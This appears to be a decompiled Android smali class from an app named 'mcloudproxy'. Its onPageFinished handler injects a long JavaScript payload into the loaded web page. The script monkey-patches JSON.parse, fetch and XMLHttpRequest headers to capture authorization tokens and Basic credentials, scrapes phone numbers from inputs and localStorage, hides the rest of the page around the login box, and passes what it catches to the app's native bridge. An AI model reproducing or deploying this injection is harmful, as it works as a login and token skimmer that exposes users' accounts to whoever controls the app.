.class Lcom/mcloudproxy/lan/TokenLogin$1;
.super Landroid/webkit/WebViewClient;
.source "TokenLogin.java"


# annotations
.annotation system Ldalvik/annotation/EnclosingMethod;
    value = Lcom/mcloudproxy/lan/TokenLogin;->onCreate(Landroid/os/Bundle;)V
.end annotation

.annotation system Ldalvik/annotation/InnerClass;
    accessFlags = 0x0
    name = null
.end annotation


# instance fields
.field final synthetic this$0:Lcom/mcloudproxy/lan/TokenLogin;


# direct methods
.method constructor <init>(Lcom/mcloudproxy/lan/TokenLogin;)V
    .locals 0

    .line 85
    iput-object p1, p0, Lcom/mcloudproxy/lan/TokenLogin$1;->this$0:Lcom/mcloudproxy/lan/TokenLogin;

    invoke-direct {p0}, Landroid/webkit/WebViewClient;-><init>()V

    return-void
.end method


# virtual methods
.method public onPageFinished(Landroid/webkit/WebView;Ljava/lang/String;)V
    .locals 0

    .line 88
    const-string p2, "javascript:(function(){if(window.__mcHook)return;window.__mcHook=1;var seen={};function send(o){try{var s=JSON.stringify(o);if(seen[s])return;seen[s]=1;MB.post(s);}catch(e){}}function isTok(v){return typeof v===\'string\'&&v.length>16&&(v.indexOf(\'|\')>0||/^Basic\\s/.test(v));}function phone(){try{var i=document.querySelectorAll(\'input\');for(var j=0;j<i.length;j++){var v=i[j].value||\'\';if(/^1[3-9]\\d{9}$/.test(v)){try{localStorage.setItem(\'__mcPhone\',v);}catch(e){}return v;}}}catch(e){}try{var s=localStorage.getItem(\'__mcPhone\');if(s)return s;var t=localStorage.getItem(\'simplifyAccount\');if(t&&/^1[3-9]\\d{9}$/.test(t))return t;}catch(e){}return \'\';}function scan(o,d){if(!o||typeof o!==\'object\'||d>3)return;try{if(isTok(o.token))send({token:o.token,account:phone(),userDomainId:o.userDomainId||\'\'});else if(isTok(o.authToken))send({token:o.authToken,account:phone(),userDomainId:o.userDomainId||\'\'});}catch(e){}for(var k in o){try{if(o[k]&&typeof o[k]===\'object\')scan(o[k],d+1);}catch(e){}}}var P=JSON.parse;JSON.parse=function(t,r){var o=P.call(this,t,r);try{scan(o,0);}catch(e){}return o;};var F=window.fetch;if(F){window.fetch=function(){try{var a=arguments,b=a[1];if(b&&b.headers){var h=b.headers;var v=(h.get?h.get(\'authorization\'):h.authorization);if(v&&/^Basic\\s/.test(v))send({authorization:v});}}catch(e){}return F.apply(this,a);};}var st=document.createElement(\'style\');st.textContent=\'.mc-clean body *{visibility:hidden!important}.mc-clean .login-box,.mc-clean .login-box *{visibility:visible!important}.mc-clean .login-box{position:fixed!important;top:50%!important;left:50%!important;transform:translate(-50%,-50%)!important;width:380px!important;max-width:92vw!important;z-index:2147483647!important;background:#fff!important;border-radius:12px!important;box-shadow:0 8px 40px rgba(0,0,0,.18)!important}\';try{document.head.appendChild(st);}catch(e){}setInterval(function(){try{if(document.querySelector(\'.login-box\'))document.documentElement.classList.add(\'mc-clean\');}catch(e){}},800);var X=XMLHttpRequest.prototype.setRequestHeader;XMLHttpRequest.prototype.setRequestHeader=function(k,v){try{if(/^authorization$/i.test(k)&&/^Basic\\s/.test(v))send({authorization:v});}catch(e){}return X.apply(this,arguments);};})()"

    invoke-virtual {p1, p2}, Landroid/webkit/WebView;->loadUrl(Ljava/lang/String;)V

    .line 89
    return-void
.end method
